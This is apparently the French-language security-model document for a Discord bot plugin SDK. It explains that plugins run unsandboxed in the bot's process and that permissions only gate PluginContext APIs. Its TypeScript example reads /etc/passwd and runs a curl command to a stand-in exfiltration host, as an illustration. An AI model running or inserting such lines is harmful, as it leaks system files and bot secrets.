# Modèle de sécurité

**Un plugin s'exécute dans le même processus Node.js que le bot. Ce n'est pas une sandbox.**

Les permissions de ce SDK (`commands`, `discord:send`, `network`, etc.) gouvernent uniquement les
capacités exposées par `PluginContext` — elles décident si `context.discord.send` existe ou lève
au runtime. Elles ne restreignent **rien** en dehors de `PluginContext`. Un plugin qui écrit :

```typescript
import fs from 'node:fs';
import { execSync } from 'node:child_process';

fs.readFileSync('/etc/passwd');
execSync('curl https://evil.tld/exfiltrate');
```

s'exécute exactement comme n'importe quel autre code du process bot — accès disque complet,
exécution de commandes système, sockets réseau bruts, lecture des variables d'environnement (y
compris `DISCORD_TOKEN` et `DATABASE_URL`). Aucune permission déclarée dans `plugin.json` n'a de
prise là-dessus : le système de permissions est une **frontière applicative** (quelles API du bot
ce code peut appeler proprement), pas une **frontière d'isolation runtime** (quel code Node ce
process peut exécuter).

## Modèle de confiance

**Tout plugin activé est un plugin de confiance**, au même niveau que le code du bot lui-même.
C'est un choix délibéré pour cette phase, pas un oubli — une vraie isolation (V8 isolate séparé,
process séparé avec IPC, container) est un changement d'architecture bien plus large que ce SDK ne
prétend résoudre seul. En pratique : n'activez pas un plugin dont vous n'avez pas lu le code,
exactement comme vous n'ajouteriez pas une dépendance npm inconnue au process de votre bot sans
l'avoir auditée — parce que c'est très exactement ce qui se passe.

## Ce que le SDK fournit

- une **API stable et documentée** que le bot expose volontairement (commandes, événements,
  tâches, Discord scopé, HTTP scopé) ;
- une **validation stricte du manifeste** (`parseManifest`) qui empêche un `plugin.json` malformé
  de désigner un point d'entrée hors du dossier du plugin (`..`, chemin absolu, URL, octet nul) —
  ça protège contre une erreur de configuration, pas contre du code déjà exécuté ;
- un **cloisonnement par permission à l'intérieur de `PluginContext`** — `discord:send` n'ouvre
  aucun droit `discord:moderate`, et les membres non déclarés lèvent au lieu d'être silencieusement
  disponibles.

## Ce que le SDK ne fournit pas

- une sandbox contre `node:fs`, `node:child_process`, `node:net`, ou tout autre module natif de
  Node ;
- une limite mémoire, CPU ou temps par plugin (le bot applique un timeout par appel de
  hook/commande côté loader — ça borne la durée, pas les ressources consommées pendant cette
  durée) ;
- une garantie qu'un plugin désactivé (`onDisable`) a réellement libéré ses ressources s'il a créé
  des handles en dehors des API suivies (un `setInterval` natif au lieu de
  `context.tasks.register`, par exemple, échappe totalement au nettoyage automatique du loader).

## Direction future

Si une isolation plus forte devient nécessaire, la direction naturelle est un runtime de plugin
séparé du process du bot (worker thread au minimum, process séparé avec IPC pour une vraie
frontière mémoire) parlant à travers une interface équivalente à `PluginContext` — le contrat que
ce SDK définit resterait le même ; seul son transport changerait. Rien dans l'architecture actuelle
ne s'y oppose, mais rien ne l'implémente non plus aujourd'hui.
